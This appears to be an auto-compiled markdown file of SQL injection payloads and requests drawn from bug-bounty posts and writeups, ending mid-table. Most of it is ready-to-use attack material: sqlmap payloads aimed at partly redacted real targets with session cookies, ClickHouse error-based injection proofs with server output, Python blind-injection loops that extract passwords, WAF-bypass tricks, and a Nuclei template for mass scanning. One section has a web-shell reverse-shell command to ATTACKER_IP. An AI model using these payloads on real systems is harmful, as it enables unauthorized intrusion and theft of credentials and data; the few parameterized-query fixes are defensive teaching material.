# Payloads — sqli

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. Unauthenticated BigQuery SQLi via WAF-bypassing error-channel extraction ($4,000)
- Researcher: @infinitelogins
- Post: https://x.com/infinitelogins/status/2110355630133322159
- Sources: `posts/infinitelogins/2026-10-14-2110355630133322159.md`

```
JSON param with `'`; boolean: `IF TRUE THEN ASSERT FALSE; END IF;` → 500 vs FALSE → 200; extract: `RAISE USING MESSAGE = <query result>`; WAF bypass: `EXECUTE/**/IMMEDIATE` and `REVERSE('AMEHCS_NOITAMROFNI')`
```

## 1. Unauthenticated SQL injection in a public quote flow ($4,000)
- Researcher: @mdp_sec
- Post: https://x.com/mdp_sec/status/2120066429223317560
- Sources: `posts/mdp_sec/2026-11-10-2120066429223317560.md`, `writeups/mdp_sec/bug-bounty-hunting-prompts-readme.md`, `writeups/mdp_sec/mdpsec-home.md`, `writeups/mdp_sec/mdpsec-privacy.md`, `writeups/mdp_sec/mdpsec-security-test.md`, `writeups/mdp_sec/platform-reports.md`

```
POST JSON to the public /retrieve endpoint; inject into the reflected field; stage a record under a controlled reference; GET the reference back to read DB-evaluated columns (second-order / write-then-read-back)
```

## 2. SQL Injection through /include/findusers.php
- Source: `telegram writeups (verbatim excerpts)`

```
461.		public function getUsersByGroupLink($groups, $criteria = null, $asobject = false, $id_as_key = false) {
462.			$ret = array();
463.	
464.			$select = $asobject ? "u.*" : "u.uid";
465.			$sql[] = "	SELECT DISTINCT {$select} "
466.					. "	FROM " . icms::$xoopsDB->prefix("users") . " AS u"
467.					. " LEFT JOIN " . icms::$xoopsDB->prefix("groups_users_link") . " AS m ON m.uid = u.uid"
468.					. "	WHERE 1 = '1'";
469.			if (! empty($groups)) {
470.				$sql[] = "m.groupid IN (" . implode(", ", $groups) . ")";
471.			}
```

## 3. SQL injection at [] [HtUS]
- Source: `telegram writeups (verbatim excerpts)`

```
Parameter: scn (POST)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: COURSEID=M101&SUBJECT=Entry Briefing&StudentName=dPbRKJwr&Submit=Submit Confirmation&scn=0'||(SELECT 0x5648745a FROM DUAL WHERE 7300=7300 AND 1308=1308)||'

    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: COURSEID=M101&SUBJECT=Entry Briefing&StudentName=dPbRKJwr&Submit=Submit Confirmation&scn=0'||(SELECT 0x47636148 FROM DUAL WHERE 1321=1321 AND (SELECT 7303 FROM(SELECT COUNT(*),CONCAT(0x7171706271,(SELECT (ELT(7303=7303,1))),0x71716b6b71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a))||'

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: COURSEID=M101&SUBJECT=Entry Briefing&StudentName=dPbRKJwr&Submit=Submit Confirmation&scn=0'||(SELECT 0x47774954 FROM DUAL WHERE 5475=5475 AND (SELECT 6347 FROM (SELECT(SLEEP(5)))eoxH))||'
---
```

## 4. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
a', (SELECT throwIf(1=1, concat('<MARKER> ch=',version())) FROM system.databases)) AS step2--
```

## 5. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
('a', (SELECT throwIf(1=1, concat('<MARKER> ch=',version())) FROM system.databases)) AS step2-- ','x') AS step2
```

## 6. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "start_time": 1789585714000000000,
  "end_time": 1789592914000000000,
  "steps": [
    {
      "step_order": 1,
      "service_name": "frontend",
      "span_name": "lets-go"
    },
    {
      "step_order": 2,
      "service_name": "a', (SELECT throwIf(1=1, concat('SQLI_POC_validate ch=',version())) FROM system.databases)) AS step2-- ",
      "span_name": "x"
    }
  ]
}
```

## 7. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{"status":"error","errorType":"internal","error":"error converting clickhouse results to list: code: 395, message: SQLI_POC_validate ch=25.12.5.44: while executing 'FUNCTION throwIf(_CAST(1_UInt8, 'UInt8'_String) :: 1, concat('SQLI_POC_validate ch='_String, version()) :: 4) -\u003e throwIf(_CAST(1_UInt8, 'UInt8'_String), concat('SQLI_POC_validate ch='_String, version())) UInt8 : 3'"}
```

## 8. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "start_time": 1789585714000000000,
  "end_time": 1789592914000000000,
  "steps": [
    {
      "step_order": 1,
      "service_name": "frontend",
      "span_name": "lets-go"
    },
    {
      "step_order": 2,
      "service_name": "a', (SELECT throwIf(1=1, concat('SQLI_POC_overview ch=',version())) FROM system.databases)) AS step2-- ",
      "span_name": "x"
    }
  ]
}
```

## 9. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{"status":"error","errorType":"internal","error":"error converting clickhouse results to list: code: 395, message: SQLI_POC_overview ch=25.12.5.44: while executing 'FUNCTION throwIf(_CAST(1_UInt8, 'UInt8'_String) :: 1, concat('SQLI_POC_overview ch='_String, version()) :: 4) -\u003e throwIf(_CAST(1_UInt8, 'UInt8'_String), concat('SQLI_POC_overview ch='_String, version())) UInt8 : 3'"}
```

## 10. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "start_time": 1789585714000000000,
  "end_time": 1789592914000000000,
  "steps": [
    {
      "step_order": 1,
      "service_name": "frontend",
      "span_name": "lets-go"
    },
    {
      "step_order": 2,
      "service_name": "a', (SELECT throwIf(1=1, concat('SQLI_POC_steps ch=',version())) FROM system.databases)) AS step2-- ",
      "span_name": "x"
    }
  ]
}
```

## 11. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{"status":"error","errorType":"internal","error":"error converting clickhouse results to list: code: 395, message: SQLI_POC_steps ch=25.12.5.44: while executing 'FUNCTION throwIf(_CAST(1_UInt8, 'UInt8'_String) :: 1, concat('SQLI_POC_steps ch='_String, version()) :: 4) -\u003e throwIf(_CAST(1_UInt8, 'UInt8'_String), concat('SQLI_POC_steps ch='_String, version())) UInt8 : 3'"}
```

## 12. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "start_time": 1789585714000000000,
  "end_time": 1789592914000000000,
  "steps": [
    {
      "step_order": 1,
      "service_name": "frontend",
      "span_name": "lets-go"
    },
    {
      "step_order": 2,
      "service_name": "a', (SELECT throwIf(1=1, concat('SQLI_POC_steps_overview ch=',version())) FROM system.databases)) AS step2-- ",
      "span_name": "x"
    }
  ],
  "step_start": 1,
  "step_end": 2
}
```

## 13. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{"status":"error","errorType":"internal","error":"error converting clickhouse results to list: code: 395, message: SQLI_POC_steps_overview ch=25.12.5.44: while executing 'FUNCTION throwIf(_CAST(1_UInt8, 'UInt8'_String) :: 1, concat('SQLI_POC_steps_overview ch='_String, version()) :: 4) -\u003e throwIf(_CAST(1_UInt8, 'UInt8'_String), concat('SQLI_POC_steps_overview ch='_String, version())) UInt8 : 3'"}
```

## 14. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "start_time": 1789585714000000000,
  "end_time": 1789592914000000000,
  "steps": [
    {
      "step_order": 1,
      "service_name": "frontend",
      "span_name": "lets-go"
    },
    {
      "step_order": 2,
      "service_name": "a', (SELECT throwIf(1=1, concat('SQLI_POC_slow-traces ch=',version())) FROM system.databases)) AS step2-- ",
      "span_name": "x"
    }
  ],
  "step_start": 1,
  "step_end": 2
}
```

## 15. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{"status":"error","errorType":"internal","error":"error converting clickhouse results to list: code: 395, message: SQLI_POC_slow-traces ch=25.12.5.44: while executing 'FUNCTION throwIf(_CAST(1_UInt8, 'UInt8'_String) :: 1, concat('SQLI_POC_slow-traces ch='_String, version()) :: 4) -\u003e throwIf(_CAST(1_UInt8, 'UInt8'_String), concat('SQLI_POC_slow-traces ch='_String, version())) UInt8 : 3'"}
```

## 16. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "start_time": 1789585714000000000,
  "end_time": 1789592914000000000,
  "steps": [
    {
      "step_order": 1,
      "service_name": "frontend",
      "span_name": "lets-go"
    },
    {
      "step_order": 2,
      "service_name": "a', (SELECT throwIf(1=1, concat('SQLI_POC_error-traces ch=',version())) FROM system.databases)) AS step2-- ",
      "span_name": "x"
    }
  ],
  "step_start": 1,
  "step_end": 2
}
```

## 17. Summary
- Source: `telegram writeups (verbatim excerpts)`

```
{"status":"error","errorType":"internal","error":"error converting clickhouse results to list: code: 395, message: SQLI_POC_error-traces ch=25.12.5.44: while executing 'FUNCTION throwIf(_CAST(1_UInt8, 'UInt8'_String) :: 1, concat('SQLI_POC_error-traces ch='_String, version()) :: 4) -\u003e throwIf(_CAST(1_UInt8, 'UInt8'_String), concat('SQLI_POC_error-traces ch='_String, version())) UInt8 : 3'"}
```

## 18. SQL Injection - Security Cipher
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
// Get user input from form
$user_id = $_POST['user_id'];
// Create SQL query
$sql = "SELECT * FROM users WHERE user_id = '$user_id'";
// Execute SQL query
$result = mysqli_query($conn, $sql);
// Process query result
if (mysqli_num_rows($result) > 0) {
while($row = mysqli_fetch_assoc($result)) {
echo "Username: " . $row["username"]. " - Email: " . $row["email"]. "<br>";
}
} else {
echo "0 results";
}
?>
```

## 19. SQL Injection - Security Cipher
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
// Get user input from form
$user_id = mysqli_real_escape_string($conn, $_POST['user_id']);
// Prepare SQL query with parameterized statement
$stmt = mysqli_prepare($conn, "SELECT * FROM users WHERE user_id = ?");
// Bind parameters to statement
mysqli_stmt_bind_param($stmt, "s", $user_id);
// Execute SQL query
mysqli_stmt_execute($stmt);
// Process query result
$result = mysqli_stmt_get_result($stmt);
if (mysqli_num_rows($result) > 0) {
while($row = mysqli_fetch_assoc($result)) {
echo "Username: " . $row["username"]. " - Email: " . $row["email"]. "<br>";
}
} else {
echo "0 results";
}
?>
```

## 20. Blind SQL Injection Walkthrough — DVWA (Low, Medium, High)
- Source: `telegram writeups (verbatim excerpts)`

```
1' AND (SELECT COUNT(*) FROM information_schema.columns 
       WHERE table_schema = database() AND table_name = 'users' 
       AND column_name = 'password') > 0 #
```

## 21. ️‍♂️ How to Hunt a Perfect 10.0 CVSS Bug Bounty Score (And You Can Too!)
- Source: `telegram writeups (verbatim excerpts)`

```
def get_data_length():
    """Binary find to check length"""
    left, right = 1, 100
    while left <= right:
        mid = (left + right) // 2
        payload = f"1 AND EXISTS(SELECT 1 FROM dual WHERE LENGTH((SELECT GROUP_CONCAT(password) FROM accounts LIMIT 1)) > {mid})"
        json_data = {"filters": {"fuel_consumption": [1, payload]}}
        r = requests.post(url, headers=headers, cookies=cookies, json=json_data)
        if "id=1207" in r.text:
            left = mid + 1
        else:
            right = mid - 1
    return right + 1
```

## 22. ️‍♂️ How to Hunt a Perfect 10.0 CVSS Bug Bounty Score (And You Can Too!)
- Source: `telegram writeups (verbatim excerpts)`

```
def test_character(position, char):
    payload = f"1 AND EXISTS(SELECT 1 FROM dual WHERE SUBSTRING((SELECT GROUP_CONCAT(password) FROM accounts LIMIT 1) FROM {position} FOR 1) = '{char}')"
    json_data = {"filters": {"fuel_consumption": [1, payload]}}
    try:
        r = requests.post(url, headers=headers, cookies=cookies, json=json_data)
        if "id=1337" in r.text:
            return char
    except:
        pass
    return None
```

## 23. SQL injection in Apache Airflow MySQL provider (CVE-2023–22884)
- Source: `telegram writeups (verbatim excerpts)`

```
sudo apt update && sudo apt -y  install wget
wget https://repo.mysql.com//mysql-apt-config_0.8.22-1_all.deb
sudo dpkg -i mysql-apt-config_0.8.22-1_all.deb
sudo apt update
sudo apt install mysql-server
```

## 24. SQL injection in Apache Airflow MySQL provider (CVE-2023–22884)
- Source: `telegram writeups (verbatim excerpts)`

```
---
version: '3'
x-airflow-common:
  &airflow-common
  # In order to add custom dependencies or upgrade provider packages you can use your extended image.
  # Comment the image line, place your Dockerfile in the directory where you placed the docker-compose.yaml
  # and uncomment the "build" line below, Then run `docker-compose build` to build the images.
  image: ${AIRFLOW_IMAGE_NAME:-apache/airflow:2.5.0}
  build: . # UNCOMMENTED LINE HERE
  environment:
    &airflow-common-env
    AIRFLOW__CORE__EXECUTOR: CeleryExecutor
    AIRFLOW__DATABASE__SQL_ALCHEMY_CONN: postgresql+psycopg2://airflow:airflow@postgres/airflow
    # For backward compatibility, with Airflow <2.3
    AIRFLOW__CORE__SQL_ALCHEMY_CONN: postgresql+psycopg2://airflow:airflow@postgres/airflow
    AIRFLOW__CELERY__RESULT_BACKEND: db+postgresql://airflow:airflow@postgres/airflow
    AIRFLOW__CELERY__BROKER_URL: redis://:@redis:6379/0
    AIRFLOW__CORE__FERNET_KEY: ''
    AIRFLOW__CORE__DAGS_ARE_PAUSED_AT_CREATION: 'true'
    AIRFLOW__CORE__LOAD_EXAMPLES: 'true'
    AIRFLOW__API__AUTH_BACKENDS: 'airflow.api.auth.backend.basic_auth'
    _PIP_ADDITIONAL_REQUIREMENTS: ${_PIP_ADDITIONAL_REQUIREMENTS:-}
  volumes:
    - ./dags:/opt/airflow/dags
    - ./logs:/opt/airflow/logs
    - ./plugins:/opt/airflow/plugins
  user: "${AIRFLOW_UID:-50000}:0"
  depends_on:
    &airflow-common-depends-on
    redis:
      condition: service_healthy
    postgres:
      condition: service_healthy
[REDACTED]
```

## 25. SQL injection in Apache Airflow MySQL provider (CVE-2023–22884)
- Source: `telegram writeups (verbatim excerpts)`

```
nc -lvnp 4242
curl  http://target-server/shell.php?cmd=bash%20-i%20%3E&%20/dev/tcp/ATTACKER_IP/4242%200%3E&1
```

## 26. Object injection in `stripe-billing-typographic` GitHub project via /auth/login
- Source: `telegram writeups (verbatim excerpts)`

```
POST /auth/login

{"email":{"email":1},"password":"1234"}
```

## 27. Object injection in `stripe-billing-typographic` GitHub project via /auth/login
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT * FROM `accounts` WHERE `email`=`email`=1
```

## 28. 1628408
- Source: `telegram writeups (verbatim excerpts)`

```
GET /█████mil/AFServices/RequestAccess.asp?selMajcom=MAT*&selbase=MXRD&Submitted=1&Appid=29&FuncID=23&App=Activity+Database+FMP HTTP/1.1
Host: ██████████.████.net:443
Cookie: ebsprod=7nchaAqvaxeCArcwSjtyE0HiG4; ASPSESSIONIDQQBSACRQ=MPHFFIECABOOKHDLEIEEOAHA
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:100.0) Gecko/20100101 Firefox/100.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: vi-VN,vi;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Dnt: 1
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Te: trailers
Connection: close
```

## 29. 1628408
- Source: `telegram writeups (verbatim excerpts)`

```
GET /██████mil/AFServices/RequestAccess.asp?selMajcom=MAT*&selbase=MXRD&Submitted=1&Appid=29&FuncID=23&App=Activity+Database+FMP HTTP/1.1
Host: ███.██████████.net:443
Cookie: ebsprod=7nchaAqvaxeCArcwSjtyE0HiG4; ASPSESSIONIDQQBSACRQ=MPHFFIECABOOKHDLEIEEOAHA
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:100.0) Gecko/20100101 Firefox/100.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: vi-VN,vi;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Connection: close
```

## 30. REST API gets `query` as parameter and executes it
- Source: `telegram writeups (verbatim excerpts)`

```
curl --location -g --request GET 'xxx.rocket.chat/api/v1/users.list?query={"roles":"admin"}' \
--header 'X-Auth-Token:  xxx' \
--header 'X-Requested-With: XMLHttpRequest' \
--header 'X-User-Id: yyy'
```

## 31. 1627970
- Source: `telegram writeups (verbatim excerpts)`

```
POST /olc/setlogin.php HTTP/1.1
Host: www.██████
Cookie: UsafNoticeConsent=1; PHPSESSID=5r61rj890ogju3dvb5ptup2mn1; session=expiry=1657062712923491
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:101.0) Gecko/20100101 Firefox/101.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 74
Origin: https://www.██████████
Referer: https://www.████/olc/sethomepage.html
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Te: trailers
Connection: close

██████████'%2b(select*from(select(sleep(5)))a)%2b'&█████████
```

## 32. 1627970
- Source: `telegram writeups (verbatim excerpts)`

```
POST parameter 'username' is vulnerable. Do you want to keep testing the others (if any)? [y/N] n
sqlmap identified the following injection point(s) with a total of 586 HTTP(s) requests:
---
Parameter: username (POST)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause
    Payload: username=-1559' OR 4924=4924 OR 'XiUq'='JgnT&██████████

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: █████' AND (SELECT 9612 FROM (SELECT(SLEEP(5)))xSGk) OR 'CPXv'='aouS&██████
---
[23:27:33] [WARNING] changes made by tampering scripts are not included in shown payload content(s)
[23:27:33] [INFO] the back-end DBMS is MySQL
web application technology: Apache
back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)
[23:27:34] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/www.█████████'

[*] ending @ 23:27:34 /2022-07-05/
```

## 33. 1627995
- Source: `telegram writeups (verbatim excerpts)`

```
POST parameter 'staff_student' is vulnerable. Do you want to keep testing the others (if any)? [y/N] n
sqlmap identified the following injection point(s) with a total of 103 HTTP(s) requests:
---
Parameter: staff_student (POST)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: staff_student=STUDENT'||(SELECT 0x6545736f FROM DUAL WHERE 6919=6919 AND 4128=4128)||'&scn=xxx&check25=0&check20=0&check20=1&check26=0&check27=0&check29=0&check24=0&comments=xx&Submit=Submit Comments

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: staff_student=STUDENT'||(SELECT 0x615a636e FROM DUAL WHERE 7192=7192 AND (SELECT 4865 FROM (SELECT(SLEEP(5)))VDbe))||'&scn=xxx&check25=0&check20=0&check20=1&check26=0&check27=0&check29=0&check24=0&comments=xx&Submit=Submit Comments
```

## 34. I Ignored a NEXT_PUBLIC_ Token for a Week. Then It Unlocked Blind SQLi and the Whole Database
- Source: `telegram writeups (verbatim excerpts)`

```
{"message":"Failed to connect to tenant database: BadRequestException: 
Tenant not found: target","statusCode":400,
"timestamp":"2026-06-25T20:44:54.652Z","path":"/"}
```

## 35. I Ignored a NEXT_PUBLIC_ Token for a Week. Then It Unlocked Blind SQLi and the Whole Database
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "error": "column member.zzz does not exist",
  "query": "SELECT member.zzz FROM member WHERE member.id = <my_id>"
}
```

## 36. - **Author/Published (RSS):** 0x7ipher / Tue, 01 Sep 2026 20:11:03 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
Input: ' AND 1=CONVERT(INT,(SELECT TOP 1 name FROM syscolumns WHERE id = OBJECT_ID('Target_Table')))--
The payload causes an SQL Server type conversion exception by attempting to convert the first user-defined table name to an integer value. In case there are database exceptions shown in the application, the name of a database table is exposed through the error messag
```

## 37. - **Author/Published (RSS):** Adini Rodini Rodney / Thu, 01 Oct 2026 16:12:01 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "filters": [
    {
      "query": "SELECT 1 FROM [INTERNAL_TABLE] WHERE [INTERNAL_CONDITIONS]",
      "operation": "in"
    }
  ]
}
```

## 38. - **Author/Published (RSS):** ⛧ Ⱡ₳₣₮M₳₦⛧ / Thu, 01 Oct 2026 17:10:52 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s -o /dev/null -w '%{size_download}\n' \
  'https://challenge-0926.challenges.intigriti.io/challenge.php?pic=YScnYg==' # a''b -> ~4089
```

## 39. SQL Injection Vulnerability on a Security Awareness website: From Database Dump to cPanel Access
- Source: `telegram writeups (verbatim excerpts)`

```
GET /get/loginbyID.php?id=5036
GET /get/overallQuiz.php?chapter=61&id=5036
```

## 40. I wanted to share an epic win with you for you. A simple way to automate blind SQLi with [Nucle](https://github.com/projectdiscovery/nuclei)i.
- Source: `telegram writeups (verbatim excerpts)`

```
id: blind-based-sqli
info:
  name: Blind based sqli (sleep)
  author: ac1d (Richard Jones ~ DefenceLogic.io)
  severity: critical
  description: url test for blind sleep payloads. 
  reference:
    - https://github.com/AssassinUKG
  tags: sqli,blind
requests:
  - method: GET
    path:
      - "{{BaseURL}}{{exts}}{{sleep_payload}}"
    #  - "{{BaseURL}}{{exts}}{{sleep_payload}}"
    payloads:
      sleep_payload:
        # mysql
        - (select*from(select(sleep(7)))a)
        - '%28select%2Afrom%28select%28sleep%287%29%29%29a%29'
        - "1%20OR%20ELT%28%5B33%5D%3D%5B33%5D%2CSLEEP%28%5B7%5D%29%29"
        - "1+AND+ELT%281337%3D1337%2CSLEEP%287%29%29"
        # MSSQL
        - ;waitfor delay '0:0:7'--
        - '%3Bwaitfor%20delay%20%270%3A0%3A7%27%2D%2D'
        # Oracle
        - 'select%201%20from%20pg%5Fsleep%287%29'
        - '%3B%28select%201%20from%20pg%5Fsleep%287%29%29'
        - '%7C%7C%28select%201%20from%20pg%5Fsleep%287%29%29'
      exts:
        - ?pid=
        - ?s=
        - ?search_id=
        - ?cat=
        - ?id=
        - ?page=
        - ?dir=
        - ?search=
        - ?category=
        - ?file=
        - ?class=
        - ?url=
        - ?news=
        - ?item=
        - ?menu=
        - ?lang=
        - ?name=
        - ?ref=
        - ?title=
        - ?view=
        - ?topic=
        - ?thread=
        - ?type=
        - ?date=
        - ?form=
        - ?join=
        - ?main=
        - ?nav=
        - ?region=
        - ?filename=
    attack: clusterbomb
    threads: 50
    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "duration>=7 && duration<=8"
      - type: word
        words:
          - "Access Denied"
          - "Error 1006"
          - "Cloudflare"
          - "403 Forbidden"
        condition: or
        part: body
        negative: true
```

## 41. I wanted to share an epic win with you for you. A simple way to automate blind SQLi with [Nucle](https://github.com/projectdiscovery/nuclei)i.
- Source: `telegram writeups (verbatim excerpts)`

```
{{baseurl}}       = The url fed into nuclei to test.
{{exts}}          = A List of extensions to use in the clusterbomb attack
{{sleep_payload}}  = The payload to use from a list of payloads
```

## 42. How I Got 4 SQLI Vulnerabilities At One Target Manually Using The Repeater Tab
- Source: `telegram writeups (verbatim excerpts)`

```
MySQL & MSSQL:       ?lugu=316+AND+(SELECT+SUBSTRING(@@version,1,1))='4'
Oracle:              ?lugu=316+AND+(SELECT+SUBSTR(version(),1,1)+FROM+DUAL)='4'
PostgreSQL:          ?lugu=316+AND+(SELECT SUBSTRING(version(), 1, 1) = '4'
```

## 43. How I Got 4 SQLI Vulnerabilities At One Target Manually Using The Repeater Tab
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT table_name
FROM information_schema.tables
WHERE table_schema = 'your_database_name';
```

## 44. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
-- ✅ Works in MySQL/MSSQL (no FROM needed)
' UNION SELECT 'abc','def'#
```

## 45. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
-- ❌ Fails in Oracle (needs FROM dual)
' UNION SELECT 'abc','def'--
```

## 46. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
' UNION SELECT 'a',NULL#    -- Test column 1
' UNION SELECT NULL,'a'#    -- Test column 2
```

## 47. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT name, description FROM products WHERE category = ''
                                                        ↑
                                            Closes the string
```

## 48. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT name, description FROM products WHERE category = ''
UNION SELECT @@version, NULL
```

## 49. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
UNION SELECT @@version, NULL
                       ↑
             Fills second column requirement
```

## 50. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT name, description 
FROM products 
WHERE category = 'USER_INPUT' 
AND released = 1
```

## 51. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT name, description 
FROM products 
WHERE category = '' 
UNION SELECT @@version, NULL#' 
AND released = 1
```

## 52. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT name, description 
FROM products 
WHERE category = ''
UNION 
SELECT @@version, NULL
```

## 53. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
Payload: ' UNION SELECT 'a','a'#
Encode: Ctrl+U → '+UNION+SELECT+'a','a'#
Result: ✅ 200 OK, both 'a' values display
```

## 54. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
Payload: ' UNION SELECT @@version, NULL#
Encode: '+UNION+SELECT+@@version,+NULL#
Result: ✅ Database version displays on page
```

## 55. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
1. Confirm SQLi (single quote test)
2. Find column count (ORDER BY with correct comment)
3. Test data types (UNION SELECT strings)
4. Extract version (@@version for MySQL/MSSQL)
5. Use # comment (cleaner for URLs)
```

## 56. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
# ❌ Vulnerable
query = f"SELECT name, desc FROM products WHERE category='{user_input}'"
```

## 57. SQL Injection UNION Attack — MySQL/Microsoft Version
- Source: `telegram writeups (verbatim excerpts)`

```
# ✅ Safe (Parameterized Query)
query = "SELECT name, desc FROM products WHERE category=?"
cursor.execute(query, (category,))
```

## 58. Day 4. The 100-Day Bug Bounty Challenge: Understanding SQL Injection Classic(In-band)
- Source: `telegram writeups (verbatim excerpts)`

```
$stmt = $conn->prepare('SELECT * FROM users WHERE username = ? AND password = ?');
$stmt->bind_param('ss', $username, $password);
$stmt->execute();
```

## 59. **The Art of SQL Injection: A Dive into Database Exploitation**
- Source: `telegram writeups (verbatim excerpts)`

```
def getUserDetails(userId):
    query = "SELECT * FROM users WHERE id=" + userId
    # ... execute query and return results
```

## 60. Find SQL injection with burp Suite scanner
- Source: `telegram writeups (verbatim excerpts)`

```
GET /endpoint?idEntity=442 HTTP/1.1
Host: www.exemple.com
```

## 61. Find SQL injection with burp Suite scanner
- Source: `telegram writeups (verbatim excerpts)`

```
GET /endpoint?idEntity=0 HTTP/1.1
Host: www.exemple.com
```

## 62. Find SQL injection with burp Suite scanner
- Source: `telegram writeups (verbatim excerpts)`

```
GET /endpoint?idEntity=44252262402+or+2346=02346 HTTP/1.1
Host: www.exemple.com
```

## 63. Find SQL injection with burp Suite scanner
- Source: `telegram writeups (verbatim excerpts)`

```
GET /endpoint?idEntity=44291517249+or+6362=6367 HTTP/1.1
Host: www.exemple.com
...
```

## 64. Find SQL injection with burp Suite scanner
- Source: `telegram writeups (verbatim excerpts)`

```
GET /endpoint?idEntity=442<payload_SQLMAP> HTTP/1.1
User-Agent: sqlmap/1.6.8#stable (https://sqlmap.org)
Host: www.exemple.com
...
```

## 65. Find SQL injection with burp Suite scanner
- Source: `telegram writeups (verbatim excerpts)`

```
GET /endpoint?idEntity=442+and+SLEEP(5)+-- HTTP/1.1
Host: www.exemple.com
```

## 66. Find SQL injection with burp Suite scanner
- Source: `telegram writeups (verbatim excerpts)`

```
GET /endpoint HTTP/1.1
Host: www.exemple.fr
Cookie: idEntitySelected=
```

## 67. Find SQL injection with burp Suite scanner
- Source: `telegram writeups (verbatim excerpts)`

```
GET /endpoint HTTP/1.1
Host: www.exemple.fr
Cookie: idEntitySelected=1+or+SLEEP(5)--
```

## 68. SQL Injection: A Beginner’s Guide PART 1
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT column_name(s) FROM table1  
UNION  
SELECT column_name(s) FROM table2;
```

## 69. *How I Find SQL Injection Vulnerabilities: My Bug Bounty Hunting Manual Testing Methodology*
- Source: `telegram writeups (verbatim excerpts)`

```
https://target.com/product?id=1 AND SLEEP(5)--
https://target.com/product?id=1' WAITFOR DELAY '0:0:5'--
```

## 70. *How I Find SQL Injection Vulnerabilities: My Bug Bounty Hunting Manual Testing Methodology*
- Source: `telegram writeups (verbatim excerpts)`

```
Database             SleepFunction                      Syntax-Example
--------            ---------------                    ----------------
MySQL                  SLEEP(n)                         1 AND SLEEP(5)--
PostgreSQL            PG_SLEEP(n)                      1 AND PG_SLEEP(5)--
MSSQL                WAITFOR DELAY                  1 WAITFOR DELAY '0:0:5'--
Oracle          DBMS_PIPE.RECEIVE_MESSAGE       1 AND DBMS_PIPE.RECEIVE_MESSAGE('x',5)--
```

## 71. *How I Find SQL Injection Vulnerabilities: My Bug Bounty Hunting Manual Testing Methodology*
- Source: `telegram writeups (verbatim excerpts)`

```
Database                  Version Query
----------                ---------------
